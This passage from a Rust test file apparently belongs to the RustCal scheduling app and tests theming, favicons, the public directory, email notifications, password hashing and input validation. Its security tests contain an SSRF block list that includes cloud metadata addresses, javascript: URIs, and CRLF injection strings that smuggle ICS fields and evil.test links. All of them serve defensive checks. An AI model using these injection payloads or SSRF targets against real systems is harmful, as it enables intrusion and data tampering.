    // Pausing conflict check on ic1 immediately drops its busy block from conflict results
    let ic1_enabled = db.toggle_calendar_source(ic1.id).unwrap();
    assert!(!ic1_enabled);
    let blocks_after_pause = db
        .list_busy_blocks_in_range(now, now + Duration::days(10))
        .unwrap();
    assert_eq!(blocks_after_pause.len(), 2);

    // Switching primary write target from G1 -> G2
    db.set_write_target_calendar(g2.id).unwrap();
    let wt = db.get_write_target_google_source().unwrap().unwrap();
    assert_eq!(wt.id, g2.id);
    assert_eq!(db.get_settings().unwrap().google_account_email, "alex@company.dev");

    // Deleting G2 removes its busy blocks and promotes G1 back as write target
    db.delete_calendar_source(g2.id).unwrap();
    let promoted = db.get_write_target_google_source().unwrap().unwrap();
    assert_eq!(promoted.id, g1.id);
    let blocks_after_del = db
        .list_busy_blocks_in_range(now, now + Duration::days(10))
        .unwrap();
    assert_eq!(blocks_after_del.len(), 1);
}

#[test]
fn appearance_v2_secondary_harmony_and_background_patterns() {
    let db = Database::open_in_memory().expect("db");

    // 1. Dark Navy primary with secondary_auto = true must NOT emit warm peach #FFF1EB
    db.update_appearance_v2(rustcal::db::AppearanceV2Update {
        layout_theme: "sidebar",
        brand_name: "Carter Studio",
        accent_color: "#0C0141",
        secondary_color: "#FFF1EB",
        secondary_auto: true,
        bg_pattern: "dots",
        bg_opacity: 18,
        surface_tone: "crisp",
        corner_style: "rounded",
        hide_powered_by: false,
        monogram_fallback: true,
        logo_data_uri: "",
        logo_filename: "",
        clear_logo: false,
        bg_image_data_uri: "",
        bg_image_filename: "",
        clear_bg_image: false,
    })
    .expect("save appearance v2 auto");

    let s_auto = db.get_settings().unwrap();
    let css_auto = rustcal::web::build_guest_theme_css(&s_auto);
    assert!(css_auto.contains("--primary:#0C0141;"));
    assert!(
        !css_auto.contains("--surface-low:#FFF1EB;"),
        "Auto secondary color should harmonize cool tint instead of warm peach: {css_auto}"
    );
    assert!(css_auto.contains("radial-gradient("));
    assert!(css_auto.contains("--input-bg:rgba("));

    // 2. Manual secondary color + custom wallpaper upload
    let valid_bg = "data:image/png;base64,iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAQAAAC1HAwCAAAAC0lEQVR42mNk+A8AAQUBAScY42YAAAAASUVORK5CYII=";
    db.update_appearance_v2(rustcal::db::AppearanceV2Update {
        layout_theme: "centered",
        brand_name: "Carter Studio",
        accent_color: "#3730A3",
        secondary_color: "#EEF2FF",
        secondary_auto: false,
        bg_pattern: "custom",
        bg_opacity: 25,
        surface_tone: "crisp",
        corner_style: "pill",
        hide_powered_by: true,
        monogram_fallback: true,
        logo_data_uri: "",
        logo_filename: "",
        clear_logo: false,
        bg_image_data_uri: valid_bg,
        bg_image_filename: "mesh.png · 0.1 KB",
        clear_bg_image: false,
    })
    .expect("save appearance v2 custom wallpaper");

    let s_custom = db.get_settings().unwrap();
    assert!(!s_custom.secondary_auto);
    assert_eq!(s_custom.secondary_color, "#EEF2FF");
    assert_eq!(s_custom.bg_pattern, "custom");
    assert_eq!(s_custom.bg_opacity, 25);
    assert_eq!(db.get_wallpaper_data_uri().unwrap(), valid_bg);
    let css_custom = rustcal::web::build_guest_theme_css(&s_custom);
    assert!(css_custom.contains("--surface-low:#EEF2FF;"));
    let expected_url = rustcal::db::wallpaper_asset_url(valid_bg).expect("wallpaper asset url");
    assert!(css_custom.contains(&expected_url));
    assert_eq!(
        rustcal::db::wallpaper_url_from_hash(&s_custom.bg_image_hash).unwrap(),
        expected_url
    );
    let (decoded_mime, decoded_bytes) =
        rustcal::db::decode_image_data_uri(valid_bg).expect("decode png data uri");
    assert_eq!(decoded_mime, "image/png");
    assert_eq!(&decoded_bytes[..4], b"\x89PNG");

    // 3. Multi-megabyte wallpaper (~3 MB raw -> 4M base64 chars) is accepted and stays compact in theme CSS
    let large_b64 = format!("data:image/png;base64,{}", "A".repeat(4_000_000));
    db.update_appearance_v2(rustcal::db::AppearanceV2Update {
        layout_theme: "sidebar",
        brand_name: "Carter Studio",
        accent_color: "#3730A3",
        secondary_color: "#EEF2FF",
        secondary_auto: false,
        bg_pattern: "custom",
        bg_opacity: 20,
        surface_tone: "crisp",
        corner_style: "rounded",
        hide_powered_by: false,
        monogram_fallback: true,
        logo_data_uri: "",
        logo_filename: "",
        clear_logo: false,
        bg_image_data_uri: &large_b64,
        bg_image_filename: "wallpaper.png · 3.00 MB",
        clear_bg_image: false,
    })
    .expect("3 MB wallpaper should be accepted");
    let s_large = db.get_settings().unwrap();
    let css_large = rustcal::web::build_guest_theme_css(&s_large);
    assert!(css_large.contains("/static/wallpaper/"));
    assert!(
        css_large.len() < 2048,
        "Theme CSS must reference immutable /static/wallpaper/:hash rather than inlining megabytes of base64 (got {} bytes)",
        css_large.len()
    );

    // 4. Oversized wallpaper (> 5 MB / > 7.2M base64 chars) and invalid URI are rejected
    let oversized_b64 = format!("data:image/png;base64,{}", "A".repeat(7_300_000));
    assert!(rustcal::db::validate_wallpaper_data_uri(&oversized_b64).is_err());
    assert!(db
        .update_appearance_v2(rustcal::db::AppearanceV2Update {
            layout_theme: "editorial",
            brand_name: "",
            accent_color: "#903F00",
            secondary_color: "#FFF1EB",
            secondary_auto: true,
            bg_pattern: "custom",
            bg_opacity: 15,
            surface_tone: "warm",
            corner_style: "rounded",
            hide_powered_by: false,
            monogram_fallback: true,
            logo_data_uri: "",
            logo_filename: "",
            clear_logo: false,
            bg_image_data_uri: "javascript:alert(1)",
            bg_image_filename: "evil.js",
            clear_bg_image: false,
        })
        .is_err());

    // 5. Reset restores defaults
    db.reset_appearance().unwrap();
    let reset = db.get_settings().unwrap();
    assert!(reset.secondary_auto);
    assert_eq!(reset.bg_pattern, "none");
    assert_eq!(reset.bg_opacity, 15);
    assert!(reset.bg_image_hash.is_empty());
    assert!(db.get_wallpaper_data_uri().unwrap().is_empty());
}

#[tokio::test]
async fn favicon_routes_brand_dynamic_accent_and_custom_logo() {
    // 1. Unit checks for SVG rendering & contrast fallback
    let brand_svg = rustcal::favicon::render_slot_pills_favicon_svg("#903F00");
    assert!(brand_svg.contains(r##"fill="#903F00""##));
    assert!(brand_svg.contains(r##"fill="#FDFBF7""##));
    assert!(brand_svg.contains(r##"fill="#FBBF24""##));
    assert!(brand_svg.contains(r##"fill="#C97A4B""##));

    let dark_green_svg = rustcal::favicon::render_slot_pills_favicon_svg("#122315");
    assert!(dark_green_svg.contains(r##"fill="#122315""##));
    assert!(dark_green_svg.contains(r##"fill="#FDFBF7""##));
    assert!(dark_green_svg.contains(r##"fill="#FBBF24""##));

    let bright_yellow_svg = rustcal::favicon::render_slot_pills_favicon_svg("#FACC15");
    assert!(bright_yellow_svg.contains(r##"fill="#FACC15""##));
    assert!(bright_yellow_svg.contains(r##"fill="#18181B""##));
    assert!(bright_yellow_svg.contains(r##"fill="#903F00""##));

    // 2. Unit checks for pure-Rust ICO (32x32 PNG-in-ICO) and 180x180 Apple Touch Icon PNG
    let ico = rustcal::favicon::brand_favicon_ico_bytes();
    assert!(ico.len() > 64);
    assert_eq!(&ico[0..6], &[0x00, 0x00, 0x01, 0x00, 0x01, 0x00]);
    assert_eq!(ico[6], 32);
    assert_eq!(ico[7], 32);
    assert_eq!(&ico[22..30], b"\x89PNG\r\n\x1a\n");

    let touch = rustcal::favicon::brand_apple_touch_icon_bytes();
    assert_eq!(&touch[0..8], b"\x89PNG\r\n\x1a\n");
    assert_eq!(&touch[12..16], b"IHDR");
    assert_eq!(u32::from_be_bytes([touch[16], touch[17], touch[18], touch[19]]), 180);
    assert_eq!(u32::from_be_bytes([touch[20], touch[21], touch[22], touch[23]]), 180);

    // 3. End-to-end HTTP router verification
    let db = Database::open_in_memory().expect("db");
    db.update_appearance_v2(rustcal::db::AppearanceV2Update {
        layout_theme: "sidebar",
        brand_name: "Carter Studio",
        accent_color: "#122315",
        secondary_color: "#EEF2FF",
        secondary_auto: true,
        bg_pattern: "none",
        bg_opacity: 15,
        surface_tone: "warm",
        corner_style: "rounded",
        hide_powered_by: false,
        monogram_fallback: true,
        logo_data_uri: "",
        logo_filename: "",
        clear_logo: false,
        bg_image_data_uri: "",
        bg_image_filename: "",
        clear_bg_image: false,
    })
    .expect("set accent color");

    let state = AppState::new(db);
    let app = rustcal::web::router(state.clone());
    let listener = tokio::net::TcpListener::bind("127.0.0.1:0")
        .await
        .expect("bind");
    let addr = listener.local_addr().expect("addr");
    let server = tokio::spawn(async move {
        let _ = axum::serve(listener, app).await;
    });

    let client = reqwest::Client::new();
    let base = format!("http://{addr}");

    // Root brand SVG, ICO, and Apple Touch Icon
    let resp_svg = client.get(format!("{base}/favicon.svg")).send().await.unwrap();
    assert_eq!(resp_svg.status(), 200);
    assert!(resp_svg
        .headers()
        .get("content-type")
        .unwrap()
        .to_str()
        .unwrap()
        .contains("image/svg+xml"));
    let svg_body = resp_svg.text().await.unwrap();
    assert!(svg_body.contains(r##"fill="#903F00""##));

    let resp_ico = client.get(format!("{base}/favicon.ico")).send().await.unwrap();
    assert_eq!(resp_ico.status(), 200);
    assert_eq!(
        resp_ico.headers().get("content-type").unwrap().to_str().unwrap(),
        "image/x-icon"
    );
    assert_eq!(resp_ico.bytes().await.unwrap().as_ref(), ico);

    let resp_touch = client
        .get(format!("{base}/apple-touch-icon.png"))
        .send()
        .await
        .unwrap();
    assert_eq!(resp_touch.status(), 200);
    assert_eq!(
        resp_touch.headers().get("content-type").unwrap().to_str().unwrap(),
        "image/png"
    );
    assert_eq!(resp_touch.bytes().await.unwrap().as_ref(), touch);

    // Dynamic accent-tinted guest favicon
    let resp_dyn = client
        .get(format!("{base}/static/favicon/122315.svg"))
        .send()
        .await
        .unwrap();
    assert_eq!(resp_dyn.status(), 200);
    assert!(resp_dyn.text().await.unwrap().contains(r##"fill="#122315""##));

    // Guest booking page links dynamic accent-tinted favicon when no custom logo is set
    let resp_guest = client.get(format!("{base}/30m")).send().await.unwrap();
    assert_eq!(resp_guest.status(), 200);
    let guest_html = resp_guest.text().await.unwrap();
    assert!(
        guest_html.contains(r#"<link rel="icon" type="image/svg+xml" href="/static/favicon/122315.svg">"#),
        "Expected accent-tinted favicon link in /30m HTML"
    );

    // Admin login page links brand versioned favicon
    let resp_login = client.get(format!("{base}/admin/login")).send().await.unwrap();
    assert_eq!(resp_login.status(), 200);
    let login_html = resp_login.text().await.unwrap();
    assert!(login_html.contains("/favicon.svg"));
    assert!(login_html.contains(r#"href="/favicon.ico""#));

    // Upload a custom PNG logo and confirm /30m links /static/logo/:hash and endpoint serves decoded PNG
    let valid_png_uri = "data:image/png;base64,iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAQAAAC1HAwCAAAAC0lEQVR42mNk+A8AAQUBAScY42YAAAAASUVORK5CYII=";
    let logo_hash = &rustcal::db::sha256_hex(valid_png_uri)[..16];
    state
        .db
        .lock()
        .unwrap()
        .update_appearance_v2(rustcal::db::AppearanceV2Update {
            layout_theme: "sidebar",
            brand_name: "Carter Studio",
            accent_color: "#122315",
            secondary_color: "#EEF2FF",
            secondary_auto: true,
            bg_pattern: "none",
            bg_opacity: 15,
            surface_tone: "warm",
            corner_style: "rounded",
            hide_powered_by: false,
            monogram_fallback: true,
            logo_data_uri: valid_png_uri,
            logo_filename: "logo.png",
            clear_logo: false,
            bg_image_data_uri: "",
            bg_image_filename: "",
            clear_bg_image: false,
        })
        .expect("set custom logo");

    let resp_guest_logo = client.get(format!("{base}/30m")).send().await.unwrap();
    assert_eq!(resp_guest_logo.status(), 200);
    let guest_logo_html = resp_guest_logo.text().await.unwrap();
    let expected_logo_href = format!("/static/logo/{logo_hash}");
    assert!(
        guest_logo_html.contains(&format!(
            r#"<link rel="icon" type="image/png" href="{expected_logo_href}">"#
        )),
        "Expected custom logo favicon link {expected_logo_href} in /30m HTML"
    );

    let resp_logo = client
        .get(format!("{base}{expected_logo_href}"))
        .send()
        .await
        .unwrap();
    assert_eq!(resp_logo.status(), 200);
    assert_eq!(
        resp_logo.headers().get("content-type").unwrap().to_str().unwrap(),
        "image/png"
    );
    let logo_bytes = resp_logo.bytes().await.unwrap();
    assert_eq!(&logo_bytes[..4], b"\x89PNG");

    server.abort();
}

#[tokio::test]
async fn public_host_directory_appearance_themes_topic_colors_and_drilldown() {
    let db = Database::open_in_memory().expect("db");
    db.bootstrap_admin_password("testpass").expect("bootstrap");

    // Create 3 topics: 2 listed on directory with distinct colors + 1 direct-link-only
    db.upsert_meeting_type_full(
        "30m",
        "Introductory Chat",
        30,
        "Google Meet",
        "First conversation to explore fit.",
        "#F97316",
        true,
    )
    .expect("30m");
    db.upsert_meeting_type_full(
        "offsite",
        "Executive Offsite Prep",
        120,
        "Google Meet",
        "Deep-dive quarterly planning.",
        "#10B981",
        true,
    )
    .expect("offsite");
    db.upsert_meeting_type_full(
        "vip-board",
        "Board & Investor Briefing",
        45,
        "Private Room",
        "Direct link only session.",
        "#3730A3",
        false,
    )
    .expect("vip-board");

    let burn = db
        .create_burn_link("30m", "Emma Clarke", false)
        .expect("burn link");

    let valid_png_uri = "data:image/png;base64,iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAQAAAC1HAwCAAAAC0lEQVR42mNk+A8AAQUBAScY42YAAAAASUVORK5CYII=";
    let avatar_hash = &rustcal::db::sha256_hex(valid_png_uri)[..16];

    // Confirm 5 MB avatar validation bounds (~3 MB accepted, >5 MB rejected)
    let large_avatar_b64 = format!("data:image/webp;base64,{}", "A".repeat(4_000_000));
    assert!(rustcal::db::validate_avatar_data_uri(&large_avatar_b64).is_ok());
    let oversized_avatar_b64 = format!("data:image/webp;base64,{}", "A".repeat(7_300_000));
    assert!(rustcal::db::validate_avatar_data_uri(&oversized_avatar_b64).is_err());

    db.update_public_profile(rustcal::db::PublicProfileUpdate {
        host_name: "Claire Bennett",
        root_mode: "directory",
        host_headline: "Executive Coach & Product Advisor",
        welcome_message: "Welcome to my scheduling page.\nChoose a session topic below.",
        avatar_data_uri: valid_png_uri,
        avatar_filename: "claire.png",
        clear_avatar: false,
    })
    .expect("update public profile");

    let state = AppState::new(db);
    let app = rustcal::web::router(state.clone());
    let listener = tokio::net::TcpListener::bind("127.0.0.1:0")
        .await
        .expect("bind");
    let addr = listener.local_addr().expect("addr");
    let server = tokio::spawn(async move {
        let _ = axum::serve(listener, app).await;
    });

    let no_redirect_client = reqwest::Client::builder()
        .redirect(reqwest::redirect::Policy::none())
        .build()
        .unwrap();
    let base = format!("http://{addr}");

    // 1. Editorial Split theme (default)
    let r_ed = no_redirect_client.get(format!("{base}/")).send().await.unwrap();
    assert_eq!(r_ed.status(), 200);
    let html_ed = r_ed.text().await.unwrap();
    assert!(html_ed.contains("Claire Bennett"));
    assert!(html_ed.contains("dir-editorial-profile"));
    assert!(html_ed.contains("Introductory Chat"));
    assert!(html_ed.contains("Executive Offsite Prep"));
    assert!(html_ed.contains("2 hr"));
    assert!(html_ed.contains("#F97316"));
    assert!(html_ed.contains("#10B981"));
    assert!(!html_ed.contains("Board &amp; Investor Briefing"));
    assert!(!html_ed.contains("/vip-board"));
    let expected_avatar_url = format!("/static/avatar/{avatar_hash}");
    assert!(html_ed.contains(&expected_avatar_url));

    // Verify immutable avatar binary endpoint
    let r_av = no_redirect_client
        .get(format!("{base}{expected_avatar_url}"))
        .send()
        .await
        .unwrap();
    assert_eq!(r_av.status(), 200);
    assert_eq!(r_av.headers().get("content-type").unwrap().to_str().unwrap(), "image/png");
    assert_eq!(&r_av.bytes().await.unwrap()[..4], b"\x89PNG");

    // 2. Minimal Centered theme -> Option A centered layout
    state
        .db
        .lock()
        .unwrap()
        .update_appearance(
            "centered",
            "Bennett Advisory",
            "#3730A3",
            "crisp",
            "pill",
            false,
            true,
            "",
            "",
            false,
        )
        .unwrap();
    let r_cen = no_redirect_client.get(format!("{base}/")).send().await.unwrap();
    assert_eq!(r_cen.status(), 200);
    let html_cen = r_cen.text().await.unwrap();
    assert!(html_cen.contains("dir-centered-header"));
    assert!(html_cen.contains("Executive Coach &amp; Product Advisor"));

    // 3. Studio Sidebar theme -> Option B sidebar + canvas layout
    state
        .db
        .lock()
        .unwrap()
        .update_appearance(
            "sidebar",
            "Bennett Advisory",
            "#091E06",
            "slate",
            "rounded",
            false,
            true,
            "",
            "",
            false,
        )
        .unwrap();
    let r_side = no_redirect_client.get(format!("{base}/")).send().await.unwrap();
    assert_eq!(r_side.status(), 200);
    let html_side = r_side.text().await.unwrap();
    assert!(html_side.contains("studio-split"));
    assert!(html_side.contains("Choose a Session"));
    assert!(html_side.contains("Introductory Chat"));
    assert!(!html_side.contains("Board &amp; Investor Briefing"));

    // 4. Drill-down /:slug for listed topic includes <- All sessions & topic dot
    let r_drill = no_redirect_client.get(format!("{base}/30m")).send().await.unwrap();
    assert_eq!(r_drill.status(), 200);
    let html_drill = r_drill.text().await.unwrap();
    assert!(html_drill.contains("All sessions"));
    assert!(html_drill.contains("#F97316"));
    assert!(html_drill.contains(&expected_avatar_url));

    // 5. Direct-link-only topic works directly and omits <- All sessions
    let r_vip = no_redirect_client
        .get(format!("{base}/vip-board"))
        .send()
        .await
        .unwrap();
    assert_eq!(r_vip.status(), 200);
    let html_vip = r_vip.text().await.unwrap();
    assert!(html_vip.contains("Board &amp; Investor Briefing"));
    assert!(!html_vip.contains("All sessions"));

    // 6. Single-use personal invite link omits <- All sessions so guest stays in invite flow
    let r_burn = no_redirect_client
        .get(format!("{base}/30m?t={}", burn.token))
        .send()
        .await
        .unwrap();
    assert_eq!(r_burn.status(), 200);
    let html_burn = r_burn.text().await.unwrap();
    assert!(html_burn.contains("Emma Clarke"));
    assert!(!html_burn.contains("All sessions"));

    // 7. Resetting Appearance must preserve Public Profile (root_mode, headline, avatar)
    state.db.lock().unwrap().reset_appearance().unwrap();
    let after_reset = state.db.lock().unwrap().get_settings().unwrap();
    assert_eq!(after_reset.root_mode, "directory");
    assert_eq!(after_reset.host_headline, "Executive Coach & Product Advisor");
    assert_eq!(after_reset.avatar_hash, avatar_hash);

    // 7b. Saving a compressed WebP avatar serves Content-Type: image/webp from /static/avatar/:hash
    let valid_webp_uri = "data:image/webp;base64,UklGRh4AAABXRUJQVlA4TBEAAAAvAAAAAAfQ//73v/+BiOh/AAA=";
    let webp_hash = &rustcal::db::sha256_hex(valid_webp_uri)[..16];
    state
        .db
        .lock()
        .unwrap()
        .update_public_profile(rustcal::db::PublicProfileUpdate {
            host_name: "",
            root_mode: "directory",
            host_headline: "Executive Coach & Product Advisor",
            welcome_message: "Welcome",
            avatar_data_uri: valid_webp_uri,
            avatar_filename: "claire.jpg · 3.40 MB → 18.2 KB",
            clear_avatar: false,
        })
        .unwrap();
    if let Ok(mut guard) = state.avatar_cache.lock() {
        *guard = None;
    }
    let r_webp = no_redirect_client
        .get(format!("{base}/static/avatar/{webp_hash}"))
        .send()
        .await
        .unwrap();
    assert_eq!(r_webp.status(), 200);
    assert_eq!(
        r_webp.headers().get("content-type").unwrap().to_str().unwrap(),
        "image/webp"
    );
    assert_eq!(state.db.lock().unwrap().get_settings().unwrap().host_name, "Claire Bennett");

    // 8. Redirect mode sends GET / to default active slug
    state
        .db
        .lock()
        .unwrap()
        .update_public_profile(rustcal::db::PublicProfileUpdate {
            host_name: "",
            root_mode: "redirect",
            host_headline: "Executive Coach & Product Advisor",
            welcome_message: "Welcome",
            avatar_data_uri: "",
            avatar_filename: "",
            clear_avatar: false,
        })
        .unwrap();
    let r_redir = no_redirect_client.get(format!("{base}/")).send().await.unwrap();
    assert!(r_redir.status().is_redirection());
    assert_eq!(
        r_redir.headers().get("location").unwrap().to_str().unwrap(),
        "/30m"
    );

    // 9. Admin tab split: Public Home Page (/) lives in /admin/appearance and saves atomically with Appearance
    let session_tok = state.db.lock().unwrap().create_admin_session().unwrap();
    let cookie_hdr = format!("rustcal_session={session_tok}");

    let r_admin = no_redirect_client
        .get(format!("{base}/admin"))
        .header("cookie", &cookie_hdr)
        .send()
        .await
        .unwrap();
    assert_eq!(r_admin.status(), 200);
    let admin_html = r_admin.text().await.unwrap();
    assert!(!admin_html.contains("Root Page Behavior"));
    assert!(admin_html.contains("/admin/appearance"));

    let r_app = no_redirect_client
        .get(format!("{base}/admin/appearance"))
        .header("cookie", &cookie_hdr)
        .send()
        .await
        .unwrap();
    assert_eq!(r_app.status(), 200);
    let app_html = r_app.text().await.unwrap();
    assert!(app_html.contains("Public Home Page"));
    assert!(app_html.contains("Root Page Behavior"));
    assert!(app_html.contains(r#"id="host-name-input""#));

    let csrf_tok = rustcal::web::csrf_token_for_session(&state, &session_tok);
    let r_save = no_redirect_client
        .post(format!("{base}/admin/appearance"))
        .header("cookie", &cookie_hdr)
        .form(&[
            ("csrf_token", csrf_tok.as_str()),
            ("root_mode", "directory"),
            ("host_name", "Claire Bennett Updated"),
            ("host_headline", "Principal Advisor"),
            ("welcome_message", "Book any session below."),
            ("avatar_data_uri", valid_webp_uri),
            ("avatar_filename", "claire.webp"),
            ("layout_theme", "centered"),
            ("brand_name", "Bennett Advisory"),
            ("accent_color", "#0F766E"),
            ("secondary_color", "#F0FDFA"),
            ("secondary_auto", "1"),
            ("bg_pattern", "dots"),
            ("bg_opacity", "15"),
            ("surface_tone", "crisp"),
            ("corner_style", "rounded"),
            ("monogram_fallback", "1"),
        ])
        .send()
        .await
        .unwrap();
    assert!(r_save.status().is_redirection());
    let updated_s = state.db.lock().unwrap().get_settings().unwrap();
    assert_eq!(updated_s.root_mode, "directory");
    assert_eq!(updated_s.host_name, "Claire Bennett Updated");
    assert_eq!(updated_s.host_headline, "Principal Advisor");
    assert_eq!(updated_s.welcome_message, "Book any session below.");
    assert_eq!(updated_s.layout_theme, "centered");
    assert_eq!(updated_s.accent_color, "#0F766E");
    assert_eq!(updated_s.avatar_hash, webp_hash);

    // 10. Versioned static assets must enforce exact version match to prevent CDN rolling-deploy cache poisoning
    let js_prefix = "/static/v3-";
    let js_start = app_html
        .find(js_prefix)
        .and_then(|_| app_html.match_indices("/static/v3-").find_map(|(idx, _)| {
            let tail = &app_html[idx..];
            let end = tail.find('"')?;
            let path = &tail[..end];
            if path.ends_with("/app.js") {
                Some(path.to_string())
            } else {
                None
            }
        }))
        .expect("versioned /static/v3-.../app.js path in /admin/appearance");
    let r_js_ok = no_redirect_client
        .get(format!("{base}{js_start}"))
        .send()
        .await
        .unwrap();
    assert_eq!(r_js_ok.status(), 200);
    assert!(r_js_ok
        .headers()
        .get("cache-control")
        .unwrap()
        .to_str()
        .unwrap()
        .contains("immutable"));
    let js_body = r_js_ok.text().await.unwrap();
    assert!(js_body.contains("avatar-file-input"));
    assert!(js_body.contains("compressAvatarImage"));

    let r_js_mismatch = no_redirect_client
        .get(format!("{base}/static/v3-000000000000/app.js"))
        .send()
        .await
        .unwrap();
    assert_eq!(r_js_mismatch.status(), 404);
    let mismatch_cc = r_js_mismatch
        .headers()
        .get("cache-control")
        .unwrap()
        .to_str()
        .unwrap();
    assert!(mismatch_cc.contains("no-store"));
    assert!(!mismatch_cc.contains("immutable"));
    assert_eq!(
        r_js_mismatch
            .headers()
            .get("cdn-cache-control")
            .unwrap()
            .to_str()
            .unwrap(),
        "no-store"
    );

    server.abort();
}

#[test]
fn owner_email_notifications_multi_calendar_rfc5322_and_gmail_scope() {
    let db = Database::open_in_memory().expect("in-memory db");

    // 1. Multi-calendar write-target email fallback when host_email & legacy google_account_email are blank
    let mut settings = db.get_settings().unwrap();
    settings.host_email = String::new();
    settings.google_account_email = String::new();
    settings.google_client_id = "test-client-id.apps.googleusercontent.com".to_string();

    let recips = rustcal::providers::resolve_notification_recipients_with_write_target(
        &settings,
        Some("owner@gmail.com"),
        "guest@company.com",
    );
    assert_eq!(recips, vec!["guest@company.com", "owner@gmail.com"]);
    assert_eq!(
        rustcal::providers::effective_owner_email(&settings, Some("owner@gmail.com")),
        "owner@gmail.com"
    );

    // 2. Google OAuth authorize URL requests gmail.send scope for owner email notifications
    let auth_url = rustcal::providers::google_oauth_authorize_url(&settings, "nonce-123");
    assert!(auth_url.contains("gmail.send"));
    assert!(auth_url.contains("calendar.events"));

    // 3. Outbound allowlist includes gmail.googleapis.com when Google OAuth is configured
    let allowed = OutboundClient::permitted_hosts(&settings);
    assert!(allowed.iter().any(|h| h == "gmail.googleapis.com"));

    // 4. RFC 5322 notification email builder supports UTF-8, Reply-To guest, notes, and .ics attachment
    let msg = rustcal::providers::build_rfc5322_notification_email(
        "\"Alexey via RustCal\" <owner@gmail.com>",
        "owner@gmail.com",
        Some("guest@company.com"),
        "New Booking: Architecture Sync with Sarah Jenkins",
        "A new meeting has been scheduled.\nAgenda / Notes: Discuss Q2 roadmap\n",
        Some((
            "BEGIN:VCALENDAR\r\nVERSION:2.0\r\nEND:VCALENDAR\r\n",
            rustcal::providers::ics_mime_type(false),
        )),
    )
    .expect("valid RFC 5322 email");
    let raw = String::from_utf8(msg.formatted()).expect("utf8 mime");
    assert!(raw.contains("To: owner@gmail.com"));
    assert!(raw.contains("Reply-To: guest@company.com"));
    assert!(raw.contains("New Booking: Architecture Sync with Sarah Jenkins"));
    assert!(raw.contains("Discuss Q2 roadmap"));
    assert!(raw.contains("invite.ics"));

    // 5. CalendarSource stores and exposes granted oauth_scopes (has_gmail_send)
    let src = db
        .add_or_update_google_source("Work Gmail", "owner@gmail.com", "primary", "tok-1")
        .unwrap();
    assert!(!src.has_gmail_send());
    db.update_calendar_source_scopes(
        src.id,
        "https://www.googleapis.com/auth/calendar.events https://www.googleapis.com/auth/gmail.send",
    )
    .unwrap();
    let reloaded = db.get_calendar_source(src.id).unwrap().unwrap();
    assert!(reloaded.has_gmail_send());
}

#[test]
fn argon2id_password_hashing_legacy_compat_and_session_rotation() {
    // RFC 4231 Test Case 2 for HMAC-SHA256 ("Jefe" / "what do ya want for nothing?")
    let rfc_mac = rustcal::security::hmac_sha256_hex(b"Jefe", "what do ya want for nothing?");
    assert_eq!(
        rfc_mac,
        "5bdcc146bf60754e6a042426089575c75a003f089d2739839dec58b964ec3843"
    );

    // Argon2id hashing and verification
    let hash = rustcal::db::hash_password("S3cur3-P@ssw0rd!");
    assert!(hash.starts_with("$argon2id$"));
    assert!(!rustcal::db::needs_password_rehash(&hash));
    assert!(rustcal::db::verify_password("S3cur3-P@ssw0rd!", &hash));
    assert!(!rustcal::db::verify_password("wrong-password", &hash));

    // Legacy sha256$ hash verification & rehash detection
    let salt = "0123456789abcdef0123456789abcdef";
    let mut legacy_digest = rustcal::db::sha256_hex(&format!("{salt}:legacy-pass"));
    for _ in 0..10_000 {
        legacy_digest = rustcal::db::sha256_hex(&format!("{salt}:{legacy_digest}"));
    }
    let legacy_stored = format!("sha256${salt}${legacy_digest}");
    assert!(rustcal::db::needs_password_rehash(&legacy_stored));
    assert!(rustcal::db::verify_password("legacy-pass", &legacy_stored));
    assert!(!rustcal::db::verify_password("wrong", &legacy_stored));

    // Bootstrap password rotation invalidates active sessions on change, preserves on same-password restart
    let db = Database::open_in_memory().unwrap();
    db.bootstrap_admin_password("initial-password").unwrap();
    let sess = db.create_admin_session().unwrap();
    assert!(db.validate_admin_session(&sess).unwrap());

    db.bootstrap_admin_password("initial-password").unwrap();
    assert!(
        db.validate_admin_session(&sess).unwrap(),
        "Restarting with the same password must keep active admin sessions"
    );

    db.bootstrap_admin_password("rotated-password").unwrap();
    assert!(
        !db.validate_admin_session(&sess).unwrap(),
        "Changing admin password must invalidate all existing sessions"
    );
}

#[test]
fn ssrf_ipv6_private_hosts_url_validation_and_ics_crlf_injection_blocked() {
    // IPv4 & IPv6 SSRF host blocking
    for blocked in [
        "127.0.0.1",
        "10.0.0.5",
        "172.16.0.1",
        "192.168.1.1",
        "169.254.169.254",
        "100.64.0.1",
        "0.0.0.0",
        "::1",
        "[::1]",
        "::ffff:127.0.0.1",
        "[::ffff:169.254.169.254]",
        "fc00::1",
        "fd12:3456::1",
        "fe80::1",
        "localhost",
        "sub.localhost",
        "service.internal",
        "printer.local",
        "redis",
        "metadata",
    ] {
        assert!(
            rustcal::outbound::is_private_or_loopback_host(blocked),
            "Expected SSRF host '{blocked}' to be blocked"
        );
    }
    assert!(!rustcal::outbound::is_private_or_loopback_host("calendar.google.com"));
    assert!(!rustcal::outbound::is_private_or_loopback_host("1.1.1.1"));

    // javascript: and non-https meeting URLs rejected
    let db = Database::open_in_memory().unwrap();
    assert!(db
        .update_video_preference("static", "javascript:alert(document.domain)")
        .is_err());
    assert!(db
        .update_video_preference("static", "http://meet.example.com/room")
        .is_err());
    assert!(db
        .update_video_preference("static", "https://meet.example.com/room")
        .is_ok());

    // Strict guest email validation blocks CRLF & header/ICS injection
    assert!(rustcal::db::validate_guest_email("guest@example.com\r\nURL:https://evil.test").is_err());
    assert!(rustcal::db::validate_guest_email("guest@example.com;CN=Evil").is_err());
    assert!(rustcal::db::validate_guest_email("not-an-email").is_err());
    assert_eq!(
        rustcal::db::validate_guest_email("alice@company.com").unwrap(),
        "alice@company.com"
    );

    // generate_booking_ics strips/escapes CRLF injection even if corrupted data existed in DB
    let settings = db.get_settings().unwrap();
    let meeting = db.get_meeting_type_by_slug("30m").unwrap().unwrap();
    let start = Utc.with_ymd_and_hms(2027, 6, 10, 10, 0, 0).unwrap();
    let malicious_booking = rustcal::db::Booking {
        id: 1,
        reference: "RC-2027-0610-ABCD\r\nX-EVIL:1".to_string(),
        manage_token: "tok123".to_string(),
        meeting_slug: "30m".to_string(),
        guest_name: "Bob\r\nBEGIN:VALARM".to_string(),
        guest_email: "bob@example.com\r\nATTACH:https://evil.test/x".to_string(),
        guest_timezone: "UTC".to_string(),
        topic: "Hello\r\nSUMMARY:Injected".to_string(),
        start_utc: start,
        end_utc: start + Duration::minutes(30),
        video_url: "https://meet.jit.si/ok\r\nX-INJECT:yes".to_string(),
